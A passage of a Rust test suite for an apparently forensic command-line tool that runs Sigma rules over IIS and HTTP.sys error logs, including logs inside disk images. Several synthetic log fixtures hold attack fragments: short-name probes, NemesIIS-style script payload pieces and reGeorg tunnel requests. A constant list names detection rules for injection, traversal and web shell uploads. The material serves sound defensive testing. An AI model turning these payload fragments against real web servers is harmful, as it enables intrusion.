        [
            ("inside.log".into(), "Scanned".into(), 2),
            ("outside.log".into(), "UnsupportedFormat".into(), 0),
        ]
    );
}

#[test]
fn explicit_log_inputs_keep_the_site_and_service_of_their_parent_folder() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    // The site folder makes this a standard web log, even with a long preamble.
    put(
        root,
        "logs/W3SVC17/access.log",
        format!("#{}\n{KEYWORD_LOG}", "x".repeat(5000)),
    );
    for (input, output) in [
        ("logs", "parent"),
        ("logs/W3SVC17", "site"),
        ("logs/W3SVC17/access.log", "file"),
    ] {
        assert_exit(&scan_jsonl(root, &["--logs", input], output), 0);
        let alerts = jsonl(&root.join(output).join("SigmaAlerts.jsonl"));
        assert_eq!(alerts.len(), KEYWORD_ALERTS);
        assert!(alerts.iter().all(|a| a["Site"] == "W3SVC17"));
    }
    // No method or protocol was logged. Only the folder identifies this as FTP.
    put(
        root,
        "logs/FTPSVC7/u_ex261210.log",
        "#Fields: date time c-ip cs-uri-stem sc-status\n2026-12-10 09:30:00 192.0.2.1 /docs/.git/ 226\n",
    );
    for (input, output) in [
        ("logs/FTPSVC7", "ftp-site"),
        ("logs/FTPSVC7/u_ex261210.log", "ftp-file"),
    ] {
        assert_exit(&scan_jsonl(root, &["--logs", input], output), 2);
        let logs = jsonl(&root.join(output).join("ScannedLogs.jsonl"));
        assert_eq!(logs[0]["Status"], "NotWeb");
        assert!(jsonl(&root.join(output).join("SigmaAlerts.jsonl")).is_empty());
    }
}

#[test]
fn anonymous_offline_hosts_stay_separate_but_rotations_correlate() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    let header = "#Fields: date time c-ip cs-method cs-uri-stem sc-status sc-win32-status\n";
    let a = format!("{header}2026-12-10 09:30:00 192.0.2.1 GET /WEB~1.CON 404 0\n");
    let b = format!("{header}2026-12-10 09:30:02 192.0.2.1 GET /movie 206 0");
    let log_a = "ServerA/C/inetpub/logs/LogFiles/W3SVC1/a.log";
    let log_b = "ServerB/C/inetpub/logs/LogFiles/W3SVC1/b.log";
    put(root, log_a, &a);
    put(root, log_b, &b);
    let count = |args: &[&str], output: &str| {
        assert_exit(&scan_jsonl(root, args, output), 0);
        let alerts = jsonl(&root.join(output).join("SigmaAlerts.jsonl"));
        assert!(alerts.iter().any(|r| r["RuleID"] == SHORT_NAME_RULE));
        alerts
            .iter()
            .filter(|r| r["RuleID"] == IIS2BLEED_CORRELATION)
            .count()
    };
    let both = ["-d", "ServerA/C", "-d", "ServerB/C"];
    assert_eq!(count(&both, "separate"), 0);
    // An explicit label lets an examiner group the two volumes as one server.
    assert_eq!(
        count(&[&both[..], &["--computer", "WEB01"]].concat(), "labelled"),
        2
    );
    put(root, "ServerA/C/inetpub/logs/LogFiles/W3SVC1/b.log", b);
    assert_eq!(count(&["-d", "ServerA/C"], "rotated"), 2);
}

// Linux permits non-UTF-8 filenames. Two different byte sequences can
// otherwise collapse to the same displayed path and the same site scope.
#[cfg(target_os = "linux")]
#[test]
fn distinct_non_utf8_log_paths_never_share_a_correlation() {
    use std::{ffi::OsStr, os::unix::ffi::OsStrExt};

    let temp = tempdir().unwrap();
    let root = temp.path();
    let logs = root.join("logs");
    let header = "#Fields: date time c-ip cs-method cs-uri-stem sc-status sc-win32-status\n";
    for (name, data) in [
        (b"server-\xfe", "09:30:00 192.0.2.1 GET /WEB~1.CON 404 0"),
        (b"server-\xff", "09:30:01 192.0.2.1 GET /asset 206 0"),
    ] {
        let folder = logs.join(OsStr::from_bytes(name)).join("W3SVC1");
        put(
            &folder,
            "requests.log",
            format!("{header}2026-12-10 {data}\n"),
        );
    }
    // Even a non-UTF-8 filename has a recognizable extension.
    fs::write(
        logs.join(OsStr::from_bytes(b"custom-\xff.LOG")),
        KEYWORD_LOG,
    )
    .unwrap();
    assert_exit(&scan_jsonl(root, &["--logs", "logs"], "out"), 0);
    let alerts = jsonl(&root.join("out/SigmaAlerts.jsonl"));
    assert!(alerts.iter().all(|r| r["RuleID"] != IIS2BLEED_CORRELATION));
    let rows = jsonl(&root.join("out/ScannedLogs.jsonl"));
    let paths: BTreeSet<_> = rows
        .iter()
        .map(|r| r["SourceFile"].as_str().unwrap())
        .collect();
    assert_eq!(paths.len(), 3);
    assert!(rows.iter().all(|r| r["Status"] == "Scanned"));
}

#[cfg(unix)]
#[test]
fn nested_discovery_failure_preserves_readable_logs_and_takes_priority_over_no_logs() {
    use std::os::unix::fs::PermissionsExt;
    let temp = tempdir().unwrap();
    let root = temp.path();
    let denied = root.join("logs/denied");
    put(root, "logs/denied/a.log", KEYWORD_LOG);
    fs::set_permissions(&denied, fs::Permissions::from_mode(0o000)).unwrap();
    let readable = fs::read_dir(&denied).is_ok();
    let none = scan_jsonl(root, &["--logs", "logs"], "none");
    put(root, "logs/readable/b.log", KEYWORD_LOG);
    let some = scan_jsonl(root, &["--logs", "logs"], "some");
    fs::set_permissions(&denied, fs::Permissions::from_mode(0o700)).unwrap();
    if readable {
        // Privileged users may bypass the mode bits.
        return;
    }
    assert_exit(&none, 3);
    assert_exit(&some, 3);
    assert_eq!(
        jsonl(&root.join("some/SigmaAlerts.jsonl")).len(),
        KEYWORD_ALERTS
    );
    let logs = jsonl(&root.join("some/ScannedLogs.jsonl"));
    assert!(logs.iter().any(|r| r["Status"] == "Failed"
        && r["SourceFile"] == "logs/denied"
        && !r["Reason"].as_str().unwrap().is_empty()));
    assert_exit(&scan_jsonl(root, &["--logs", "missing"], "invalid"), 2);
    assert!(!root.join("invalid").exists());
}

#[test]
fn closed_stdout_does_not_stop_scanning_or_panic_when_printing_rule_notices() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    put(root, "u_ex261210.log", KEYWORD_LOG);
    for args in [
        &["--logs", "u_ex261210.log", "-o", "out", "--format", "jsonl"][..],
        &["--rule-notices"],
    ] {
        let (reader, writer) = std::io::pipe().unwrap();
        drop(reader);
        let result = Command::new(env!("CARGO_BIN_EXE_kumade"))
            .arg("sigma-scan")
            .args(args)
            .current_dir(root)
            .stdout(writer)
            .output()
            .unwrap();
        assert_exit(&result, 0);
        assert!(result.stderr.is_empty());
    }
    assert_eq!(
        jsonl(&root.join("out/SigmaAlerts.jsonl")).len(),
        KEYWORD_ALERTS
    );
}

#[test]
fn local_rules_are_added_and_checked_before_any_output() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    put(root, "u_ex260101.log", KEYWORD_LOG);
    put(
        root,
        "rules/index.yml",
        "title: Index page\nid: 5f9c1f57-2f43-4a5e-9d55-1b7d1d4b0b5e\nlogsource:\n  category: webserver\ndetection:\n  selection:\n    cs-uri-stem: /index.aspx\n  condition: selection\nlevel: low\n",
    );
    // Rules for other log sources are skipped.
    put(
        root,
        "rules/process.yml",
        "title: Process\nlogsource:\n  category: process_creation\n  product: windows\ndetection:\n  selection:\n    Image|endswith: '\\cmd.exe'\n  condition: selection\nlevel: low\n",
    );
    let result = kumade(
        &[
            "sigma-scan",
            "-q",
            "--logs",
            "u_ex260101.log",
            "--rules",
            "rules",
            "-o",
            "out",
            "--format",
            "jsonl",
        ],
        root,
    );
    assert_exit(&result, 0);
    let alerts = jsonl(&root.join("out/SigmaAlerts.jsonl"));
    let local: Vec<_> = alerts
        .iter()
        .filter(|r| r["RuleTitle"] == "Index page")
        .collect();
    assert_eq!(local.len(), 1);
    assert_eq!(local[0]["SourceLine"], 3);
    assert_eq!(local[0]["RuleSource"], "index.yml");

    put(
        root,
        "bad/broken.yml",
        "title: Broken\nlogsource:\n  category: webserver\ndetection:\n  condition: missing\n",
    );
    let result = kumade(
        &[
            "sigma-scan",
            "-q",
            "--logs",
            "u_ex260101.log",
            "--rules",
            "bad",
            "-o",
            "out2",
        ],
        root,
    );
    assert_exit(&result, 2);
    assert!(!root.join("out2").exists());
}

#[test]
fn reports_no_logs_unreadable_logs_and_rule_notices() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    fs::create_dir_all(root.join("empty/Windows")).unwrap();
    let result = kumade(&["sigma-scan", "-q", "-d", "empty", "-o", "out"], root);
    assert_exit(&result, 2);
    assert!(
        String::from_utf8_lossy(&result.stderr)
            .contains("No supported IIS W3C or HTTPERR logs were found")
    );

    let notices = kumade(&["sigma-scan", "--rule-notices"], root);
    assert_exit(&notices, 0);
    let text = String::from_utf8_lossy(&notices.stdout);
    for expected in ["Detection Rule License", "Apache License", "MIT License"] {
        assert!(text.contains(expected), "{expected}");
    }

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        put(root, "logs/u_ex260101.log", KEYWORD_LOG);
        put(root, "logs/u_ex260102.log", KEYWORD_LOG);
        let locked = root.join("logs/u_ex260102.log");
        fs::set_permissions(&locked, fs::Permissions::from_mode(0o000)).unwrap();
        // Root can still read the file, so only check the partial result where it is denied.
        if fs::File::open(&locked).is_err() {
            let result = kumade(
                &["sigma-scan", "-q", "--logs", "logs", "-o", "partial"],
                root,
            );
            assert_exit(&result, 3);
            let logs = fs::read_to_string(root.join("partial/ScannedLogs.csv")).unwrap();
            assert!(logs.contains("u_ex260102.log,ReadError,0,0,"), "{logs}");
            assert!(logs.contains("u_ex260101.log,Scanned,2,0,"), "{logs}");
        }
        fs::set_permissions(&locked, fs::Permissions::from_mode(0o644)).unwrap();
    }
}

#[cfg(target_pointer_width = "64")]
#[test]
fn image_scan_reads_logs_inside_ntfs() {
    use fstool::{
        block::{BlockDevice, FileBackend},
        fs::{FileMeta, ntfs::Ntfs},
        part::{Gpt, Partition, PartitionKind, PartitionTable, slice_partition},
    };
    let temp = tempdir().unwrap();
    let root = temp.path();
    {
        let mut disk = FileBackend::create(root.join("web.dd"), 66 << 20).unwrap();
        let table = Gpt::build(vec![Partition::new(
            2048,
            131072,
            PartitionKind::MicrosoftBasicData,
        )])
        .unwrap();
        table.write(&mut disk).unwrap();
        {
            let mut volume = slice_partition(&table, &mut disk, 0).unwrap();
            let mut ntfs = Ntfs::format(&mut volume, &Default::default()).unwrap();
            let meta = FileMeta::default();
            for path in [
                "/inetpub",
                "/inetpub/logs",
                "/inetpub/logs/LogFiles",
                "/inetpub/logs/LogFiles/W3SVC1",
            ] {
                ntfs.create_dir(&mut volume, path, meta).unwrap();
            }
            ntfs.create_file_from_reader(
                &mut volume,
                "/inetpub/logs/LogFiles/W3SVC1/u_ex261210.log",
                &mut IIS2BLEED_LOG.as_bytes(),
                IIS2BLEED_LOG.len() as u64,
                meta,
            )
            .unwrap();
            ntfs.create_file_from_reader(
                &mut volume,
                "/inetpub/logs/LogFiles/W3SVC1/export.txt",
                &mut KEYWORD_LOG.as_bytes(),
                KEYWORD_LOG.len() as u64,
                meta,
            )
            .unwrap();
            ntfs.flush(&mut volume).unwrap();
        }
        disk.sync().unwrap();
    }
    let result = kumade(
        &[
            "sigma-scan",
            "-q",
            "--image",
            "web.dd",
            "--computer",
            "WEB",
            "-o",
            "out",
            "--format",
            "jsonl",
        ],
        root,
    );
    assert_exit(&result, 0);
    let alerts = jsonl(&root.join("out/SigmaAlerts.jsonl"));
    assert_eq!(
        alert_lines(&alerts, "u_ex261210.log"),
        expected(&[
            (SHORT_NAME_RULE, &[4, 5, 8, 10]),
            (NOACCESS_RULE, &[6]),
            (IIS2BLEED_CORRELATION, &[4, 5, 6]),
        ])
    );
    assert!(alerts.iter().all(|r| r["Comp"] == "WEB"));

    assert!(alert_lines(&alerts, "export.txt").is_empty());

    // Add an encrypted partition after the readable one. The IIS results
    // survive in both image formats, but the scan must report partial coverage.
    let dd = root.join("web.dd");
    {
        let mut disk = FileBackend::open(&dd).unwrap();
        let start = 2048 + 131072;
        let table = Gpt::build(vec![
            Partition::new(2048, 131072, PartitionKind::MicrosoftBasicData),
            Partition::new(start, 1024, PartitionKind::MicrosoftBasicData),
        ])
        .unwrap();
        table.write(&mut disk).unwrap();
        let mut boot = [0u8; 512];
        boot[3..11].copy_from_slice(b"-FVE-FS-");
        boot[510..].copy_from_slice(&[0x55, 0xaa]);
        disk.write_at(start * 512, &boot).unwrap();
        disk.sync().unwrap();
    }
    let mut file = fs::File::open(dd).unwrap();
    let mut options = ewf_image::SequentialOptions::new(file.metadata().unwrap().len());
    options.write.format = ewf_image::WriteFormat::Ewf1Physical;
    options.write.compression = ewf_image::WriteCompression::Zlib;
    let mut writer = ewf_image::SequentialWriter::create(root.join("web.E01"), options).unwrap();
    std::io::copy(&mut file, &mut writer).unwrap();
    writer.finish().unwrap();
    for (input, output) in [("web.dd", "partial-dd"), ("web.E01", "partial-ewf")] {
        assert_exit(&scan_jsonl(root, &["--image", input], output), 3);
        let logs = jsonl(&root.join(output).join("ScannedLogs.jsonl"));
        assert!(
            logs.iter()
                .any(|r| r["Status"] == "Scanned" && r["Requests"] == 10)
        );
        assert!(
            logs.iter()
                .any(|r| r["Status"] == "Failed"
                    && r["Reason"].as_str().unwrap().contains("BitLocker")),
            "{logs:?}"
        );
        let partial = jsonl(&root.join(output).join("SigmaAlerts.jsonl"));
        assert!(alert_lines(&partial, "export.txt").is_empty());
        assert_eq!(
            alert_lines(&partial, "u_ex261210.log"),
            alert_lines(&alerts, "u_ex261210.log")
        );
    }
}

#[test]
#[ignore = "requires the public W3C logs; see THIRD_PARTY_NOTICES/sigma/README.md"]
fn independently_labelled_public_logs() {
    use sha2::{Digest, Sha256};
    let temp = tempdir().unwrap();
    let src = std::path::PathBuf::from(
        std::env::var_os("KUMADE_IIS_FIXTURES").expect("set KUMADE_IIS_FIXTURES"),
    );
    for (name, sha, n) in [
        (
            "w3c_lab.log",
            "a4e1c162bc299716f98f829b1b890adab133812f27581569a96294d7c8424f0f",
            31,
        ),
        (
            "benign.log",
            "18cca6032c0479034bb549a1cc3a35de5022f6c49bd5f373e5beb125c7850407",
            16,
        ),
        (
            "ansi_cp1252.log",
            "c6143674393f2c0c78d3758c2cd1967b316b42b4f289a0286716c25662595a70",
            2,
        ),
        (
            "w3svc.log",
            "4459170de49e248b62c439f60ae2c2aef78bf6de4af87a90c0416815aebb2866",
            55,
        ),
        (
            "splunk_iis2bleed.log",
            "e3a340dd631d1e3deec826bddb7e1f783a474f62120e1cc647924e4e2d42dbe0",
            18,
        ),
    ] {
        let file = src.join(name);
        assert_eq!(
            Sha256::digest(fs::read(&file).unwrap())
                .iter()
                .map(|b| format!("{b:02x}"))
                .collect::<String>(),
            sha,
            "{name}"
        );
        let out = temp.path().join(name);
        let result = kumade(
            &[
                "sigma-scan",
                "-q",
                "--logs",
                file.to_str().unwrap(),
                "-o",
                out.to_str().unwrap(),
                "--format",
                "jsonl",
            ],
            temp.path(),
        );
        assert_exit(&result, 0);
        let logs = jsonl(&out.join("ScannedLogs.jsonl"));
        assert_eq!(logs[0]["Requests"], n, "{name}");
        let alerts = jsonl(&out.join("SigmaAlerts.jsonl"));
        match name {
            "benign.log" => assert!(alerts.is_empty()),
            "ansi_cp1252.log" => {
                assert_eq!(alerts.len(), 1);
                assert_eq!(alerts[0]["SourceLine"], 2);
            }
            // Two runs of the exploit, each requesting WEB~1.CON twice. IIS logged the range
            // reads as 200, not 206, so the correlation has nothing to pair them with.
            "splunk_iis2bleed.log" => assert_eq!(
                alert_lines(&alerts, name),
                expected(&[(SHORT_NAME_RULE, &[9, 10, 17, 18])])
            ),
            "w3c_lab.log" => {
                let high: BTreeSet<_> = alerts
                    .iter()
                    .filter(|r| matches!(r["Level"].as_str(), Some("high" | "critical")))
                    .map(|r| r["SourceLine"].as_u64().unwrap())
                    .collect();
                assert_eq!(high, BTreeSet::from([21, 22, 23, 29, 30, 31, 32, 33]));
                assert!(alerts.iter().any(|r| r["SourceLine"] == 29
                    && r["RuleID"] == "909e6939-c402-44fe-a22d-9aa41143ddda"));
            }
            // The five NemesIIS rules, IIS2heal's payload-fragment and scanner rules, and the
            // path traversal rule for the parent segments in the exploit paths.
            _ => assert_eq!(
                alerts
                    .iter()
                    .map(|r| r["RuleID"].as_str().unwrap())
                    .collect::<BTreeSet<_>>()
                    .len(),
                8
            ),
        }
    }
}

// Modern HTTP.sys logs write a single cs-uri and can include a stream ID.
// Simulate rotation, one damaged row and an invalid layout, then resume site logging.
const HTTPERR: &str = concat!(
    "\u{feff}#Software: Microsoft HTTP API 2.0\r\n",
    "#Fields: date time c-ip c-port s-ip s-port cs-version cs-method cs-uri streamid sc-status s-siteid s-reason s-queuename\r\n",
    "2026-01-01 04:01:02 192.0.2.3 51234 192.0.2.8 443 HTTP/2 GET /a%3Fb?k=one?two 7 - 12 QueueFull Pool+A\r\n",
    "2026-01-01 04:01:03 ::1 51235 ::1 443 - - - - - - Timer_ConnectionIdle -\r\n",
    "a short line\n",
    "#Fields: time date cs-uri c-ip cs-method sc-status s-reason\n",
    "04:01:04 2026-01-01 /page.aspx?tag=#End+ExternalSource?ref=HttpContext.Current 192.0.2.3 GET 503 Connection_Abandoned_By_ReqQueue\n",
    "04:01:05 2026-01-01 /info? 192.0.2.3 GET 503 QueueFull\n",
    "#Fields: date time cs-uri cs-uri-stem c-ip cs-method sc-status s-reason\n",
    "2026-01-01 04:01:06 /bad /bad 192.0.2.3 GET 503 QueueFull\n",
    "#Fields: date time c-ip cs-method cs-uri-stem sc-status sc-win32-status\n",
    "2026-01-01 04:01:07 192.0.2.3 GET /WEB~1.CON 404 0\n",
    "#Fields: date time c-ip cs-method cs-uri sc-status s-reason\n",
    "2026-01-01 04:01:08 192.0.2.3 GET /x 206 Client_Reset\n",
    "2026-01-01 04:01:09 192.0.2.3 GET /docs?q=#End+ExternalSource 503 QueueFull\n",
    // The HTTP API 1.0 layout in Microsoft's HTTP 400 example omits c-ip.
    "#Software: Microsoft HTTP API 1.0\n",
    "#Fields: date time cs-version cs-method cs-uri sc-status s-reason\n",
    "2026-01-01 04:01:10 HTTP/1.1 GET /example 400 FieldLength\n",
);
const ERROR_RULE: &str = r#"title: Inspect HTTP error URI
logsource: {category: webserver, service: iis}
detection:
  uri:
    IISLogType: HTTPERR
    cs-uri|re: '^/a%3Fb\?k=one\?two$'
    c-uri|re: '^/a%3Fb\?k=one\?two$'
    cs-uri-stem: '/a%3Fb'
    cs-uri-query|re: '^k=one\?two$'
    s-reason: QueueFull
  trailing:
    c-uri|re: '^/info\?$'
  idle:
    s-reason: Timer_ConnectionIdle
  short_layout:
    IISLogType: HTTPERR
    s-reason: FieldLength
  condition: uri or trailing or idle or short_layout
level: low
"#;

fn check_error_matches(alerts: &[Value]) {
    let selected: Vec<_> = alerts
        .iter()
        .filter(|a| a["RuleTitle"] == "Inspect HTTP error URI")
        .collect();
    assert_eq!(
        selected
            .iter()
            .map(|a| a["SourceLine"].as_u64().unwrap())
            .collect::<Vec<_>>(),
        [3, 4, 8, 18]
    );
    let first = selected[0];
    assert_eq!(first["LogType"], "HTTPERR");
    assert_eq!(first["Timestamp"], "2026-01-01T04:01:02Z");
    assert_eq!(first["LoggedURI"], "/a%3Fb?k=one?two");
    assert_eq!(first["URIStem"], "/a%3Fb");
    assert_eq!(first["URIQuery"], "k=one?two");
    assert!(first["Status"].is_null() && first["Site"].is_null());
    assert_eq!(first["ErrorReason"], "QueueFull");
    assert_eq!(first["QueueName"], "Pool+A");
    assert_eq!(first["SiteID"], "12");
    assert_eq!(first["StreamID"], "7");
    assert_eq!(first["ClientPort"], "51234");
    assert_eq!(first["HTTPVersion"], "HTTP/2");
    assert!(selected[1]["URIStem"].is_null() && selected[1]["URIQuery"].is_null());
    assert!(selected[1]["LoggedURI"].is_null());
    assert_eq!(selected[2]["LoggedURI"], "/info?");
    assert_eq!(selected[2]["URIQuery"], "");
    assert!(selected[2]["QueueName"].is_null());
    assert!(selected[3]["ClientIP"].is_null());
    assert_eq!(selected[3]["HTTPVersion"], "HTTP/1.1");
    assert_eq!(selected[3]["URIStem"], "/example");
    assert_eq!(selected[3]["Status"], "400");
    // The HTTP.sys disconnect on line 14 must never complete the access-log
    // staging request on line 12, even with the same client, time and directory.
    assert!(alerts.iter().all(|a| a["RuleID"] != IIS2BLEED_CORRELATION));
    assert!(
        alerts
            .iter()
            .any(|a| a["SourceLine"] == 12 && a["LogType"] == "IIS" && a["LoggedURI"].is_null())
    );
}

#[test]
fn httperr_is_scanned_in_a_volume_and_by_explicit_path() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    let log = "C/Windows/System32/LogFiles/HTTPERR/HTTPERR2.LOG";
    put(root, log, HTTPERR);
    put(root, "error.yml", ERROR_RULE);
    for (opt, input, out) in [("-d", "C", "volume"), ("--logs", log, "explicit")] {
        let result = scan_jsonl(root, &[opt, input, "--rules", "error.yml"], out);
        assert_exit(&result, 0);
        let logs = jsonl(&root.join(out).join("ScannedLogs.jsonl"));
        assert_eq!(logs.len(), 1);
        assert_eq!(logs[0]["Requests"], 1);
        assert_eq!(logs[0]["HTTPERRRecords"], 7);
        assert_eq!(logs[0]["MalformedRows"], 2);
        let alerts = jsonl(&root.join(out).join("SigmaAlerts.jsonl"));
        check_error_matches(&alerts);
        assert!(alerts.iter().any(|a| a["RuleID"] == NEMESIIS_PAYLOAD
            && a["SourceLine"] == 7
            && a["Status"] == "503"));
    }
    let result = kumade(
        &[
            "sigma-scan",
            "--logs",
            "C",
            "--rules",
            "error.yml",
            "-o",
            "csv",
        ],
        root,
    );
    assert_exit(&result, 0);
    let mut reader = csv::Reader::from_path(root.join("csv/SigmaAlerts.csv")).unwrap();
    let first = reader
        .deserialize::<std::collections::HashMap<String, String>>()
        .next()
        .unwrap()
        .unwrap();
    assert_eq!(first["LogType"], "HTTPERR");
    assert_eq!(first["ErrorReason"], "QueueFull");
    assert_eq!(first["LoggedURI"], "/a%3Fb?k=one?two");
    assert_eq!(first["URIQuery"], "k=one?two");
}

#[test]
fn httperr_directive_filter_preserves_recovered_site_log_matches() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    // A UTF-8 line separator misread as Windows-1252 starts with a letter.
    // Only the recovered view has a word boundary after ExternalSource.
    let log = concat!(
        "#Fields: date time c-ip cs-method cs-uri-stem sc-status\n",
        "2026-01-01 01:01:01 192.0.2.3 GET /ref/#End+ExternalSource\u{e2}\u{20ac}\u{a8}note 400\n",
    );
    put(root, "site.log", log);
    assert_exit(&scan_jsonl(root, &["--logs", "site.log"], "out"), 0);
    let alerts = jsonl(&root.join("out/SigmaAlerts.jsonl"));
    assert!(
        alerts
            .iter()
            .any(|r| r["RuleID"] == NEMESIIS_PAYLOAD && r["LogType"] == "IIS"),
        "{alerts:?}"
    );
}

#[test]
fn httperr_directives_need_context_and_do_not_imply_a_site_response() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    let log = concat!(
        "#Fields: date time c-ip cs-method cs-uri sc-status s-reason\n",
        "2026-01-01 01:01:01 192.0.2.3 GET /ref/#End+ExternalSource+HttpContext.Current 503 QueueFull\n",
        "2026-01-01 01:01:02 192.0.2.3 GET /ref?x=%23End%20ExternalSource+Response.Write - Client_Reset\n",
        "2026-01-01 01:01:03 192.0.2.3 GET /ref?x=WScript.Shell+%23END%09EXTERNALSOURCE 200 Client_Reset\n",
        "2026-01-01 01:01:04 192.0.2.3 GET /docs?q=#End+ExternalSource 503 QueueFull\n",
        "2026-01-01 01:01:05 192.0.2.3 GET /docs?term=Response.Write 200 Client_Reset\n",
        "2026-01-01 01:01:06 192.0.2.3 GET /docs?q=%23End%20ExternalSource 200 Client_Reset\n",
    );
    fs::write(root.join("httperr1.log"), log).unwrap();
    let result = scan_jsonl(root, &["--logs", "httperr1.log"], "out");
    assert_exit(&result, 0);
    let stderr = String::from_utf8_lossy(&result.stderr);
    let alerts = jsonl(&root.join("out").join("SigmaAlerts.jsonl"));
    assert!(!stderr.contains("custom IIS correlations"), "{stderr}");
    assert_eq!(alerts.len(), 3, "{alerts:?}");
    for (i, row) in alerts.iter().enumerate() {
        assert_eq!(row["SourceLine"], i + 2);
        assert_eq!(row["RuleID"], NEMESIIS_PAYLOAD);
        assert_eq!(row["Level"], "high");
    }
}

#[test]
fn httperr_custom_correlation_warns_once_and_respects_generate() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    let errors = concat!(
        "#Fields: date time c-ip cs-method cs-uri sc-status s-reason\n",
        "2026-01-01 01:01:01 192.0.2.3 GET /report 503 QueueFull\n",
        "2026-01-01 01:01:02 192.0.2.3 GET /report 503 QueueFull\n",
    );
    let site = concat!(
        "#Fields: date time c-ip cs-method cs-uri-stem sc-status\n",
        "2026-01-01 01:01:03 192.0.2.3 GET /report 200\n",
        "2026-01-01 01:01:04 192.0.2.3 GET /report 200\n",
    );
    let policy = r#"title: Report request
name: report_get
logsource: {category: webserver, service: iis}
detection:
  selection:
    cs-uri-stem: /report
  condition: selection
level: low
---
title: Two reports
correlation:
  type: event_count
  rules: [report_get]
  group-by: c-ip
  timespan: 5m
  condition: {gte: 2}
GENERATE
level: medium
"#;
    for (dir, input, generate, excluded, hidden, count) in [
        ("default", errors, "", true, true, 0),
        ("retained", errors, "  generate: true", true, false, 2),
        ("ordinary", site, "", false, false, 2),
        (
            "unrelated",
            &errors.replace("/report", "/other"),
            "",
            false,
            false,
            0,
        ),
    ] {
        fs::write(root.join("requests.log"), input).unwrap();
        fs::write(root.join("rules.yml"), policy.replace("GENERATE", generate)).unwrap();
        let result = scan_jsonl(
            root,
            &["--logs", "requests.log", "--rules", "rules.yml"],
            dir,
        );
        assert_exit(&result, 0);
        let stderr = String::from_utf8_lossy(&result.stderr);
        let alerts = jsonl(&root.join(dir).join("SigmaAlerts.jsonl"));
        assert_eq!(
            stderr.matches("custom IIS correlations").count(),
            usize::from(excluded),
            "{stderr}"
        );
        assert_eq!(stderr.contains("generate: true"), hidden, "{stderr}");
        if excluded {
            assert!(stderr.contains("base-rule matches: 2"), "{stderr}");
            let suppressed = if hidden { 2 } else { 0 };
            assert!(
                stderr.contains(&format!("standalone alerts suppressed: {suppressed}")),
                "{stderr}"
            );
        }
        assert_eq!(alerts.len(), count, "{alerts:?}");
        let title = if excluded {
            "Report request"
        } else {
            "Two reports"
        };
        assert!(alerts.iter().all(|r| r["RuleTitle"] == title));
    }
}

#[test]
fn regeorg_requires_two_logged_nulls_not_omitted_columns() {
    const RULE_ID: &str = "2ea44a60-cfda-11ea-87d0-0242ac130003";
    // The null checks belong to the upstream rule. Keep the distinction
    // between a logged dash and a field the site never recorded.
    let log = concat!(
        "#Fields: cs-method cs-uri-stem cs-uri-query cs(User-Agent) cs(Referer) sc-status\n",
        "POST /test cmd=read - - 200\n",
        "POST /test cmd=read Browser - 200\n",
        "POST /test cmd=read - intranet 200\n",
        "GET /test cmd=read - - 200\n",
        "POST /test action=view - - 200\n",
        "#Fields: cs-method cs-uri-stem cs-uri-query cs(User-Agent) sc-status\n",
        "POST /test cmd=read - 200\n",
        "#Fields: cs-method cs-uri-stem cs-uri-query sc-status\n",
        "POST /test cmd=read 200\n",
        "#Fields: cs-referrer cs-user-agent cs-method cs-uri-stem cs-uri-query sc-status\n",
        "- - POST /test cmd=read 200\n",
    );
    let tmp = tempdir().unwrap();
    let root = tmp.path();
    put(root, "logs/W3SVC1/u_ex261215.log", log);
    assert_exit(&scan_jsonl(root, &["--logs", "logs"], "results"), 0);
    let alerts = jsonl(&root.join("results/SigmaAlerts.jsonl"));
    let lines = alerts
        .iter()
        .filter(|r| r["RuleID"] == RULE_ID)
        .map(|r| r["SourceLine"].as_u64().unwrap())
        .collect::<Vec<_>>();
    assert_eq!(lines, [2, 12]);
}

const SQLI: &str = "2a16c189-607d-498b-9d98-b889395b4261";
const MSSQL_COMMAND: &str = "49d9919e-6646-435a-ad26-e0b5191cfa50";
const XSS: &str = "6604ed87-0a29-426f-a675-59a1842e2598";
const COMMAND_INJECTION: &str = "e2327799-5bb9-4da5-8622-1ae78aa39780";
const PATH_TRAVERSAL: &str = "69d8ae92-5b1d-4dee-ad1b-4d08eac8ae67";
const SSRF: &str = "0cebaba6-438f-4a2a-acdd-d5e1fc83dc81";
const SENSITIVE_FILE: &str = "ab9f3a6c-9c1d-4a02-85b0-d60af7298a76";
const UPLOAD_SCRIPT: &str = "76a9fcb7-278a-4086-a069-ff8a4679038b";
const WEBDAV: &str = "18251158-39bb-4a53-a6f4-6128a9549764";
const SCANNER_AGENT: &str = "628cc8d8-1c17-4af7-ad90-5c9fc4465058";
const FORCED_BROWSING: &str = "6f97c1b5-2c13-4d52-bf5a-09f2de81f8ae";
const BRUTE_FORCE: &str = "453739b3-74b2-419a-baa1-c6947e09c4e5";
const WEBDAV_MOVE_OR_COPY: &str = "3fa01881-8893-4cce-a0e2-c473b65440a2";
const EXCHANGE_ROUTE: &str = "03e19001-c6f0-448c-b62e-d93560c108bc";
const EXCHANGE_POST: &str = "c97dc2ea-ffb5-4dee-be9e-52a0f963b7f3";
const SHAREPOINT_TOOLPANE: &str = "93ae6b30-6742-40e6-bbc2-88836e2ec2d0";
const SHAREPOINT_SPINSTALL: &str = "4db57236-f133-433f-abc0-211b8a873040";
const SHORT_NAME_PROBE: &str = "cea65448-fdf9-4727-886c-c9101b8b4550";
const F5_POST: &str = "84128bad-b12a-4683-8024-b0ca4db72be4";
const WEB_ATTACK_RULES: &[&str] = &[
    SQLI,
    MSSQL_COMMAND,
    XSS,
    COMMAND_INJECTION,
    PATH_TRAVERSAL,
    SSRF,
    SENSITIVE_FILE,
    UPLOAD_SCRIPT,
    WEBDAV,
    SCANNER_AGENT,
    FORCED_BROWSING,
    BRUTE_FORCE,
    WEBDAV_MOVE_OR_COPY,
    EXCHANGE_ROUTE,
    EXCHANGE_POST,
    SHAREPOINT_TOOLPANE,
    SHAREPOINT_SPINSTALL,
    SHORT_NAME_PROBE,
    F5_POST,
];

/// Scan one W3C log and return the web attack alerts by rule and line.
fn web_attack_alerts(name: &str, log: &str) -> BTreeSet<(String, u64)> {
    let temp = tempdir().unwrap();
    let root = temp.path();
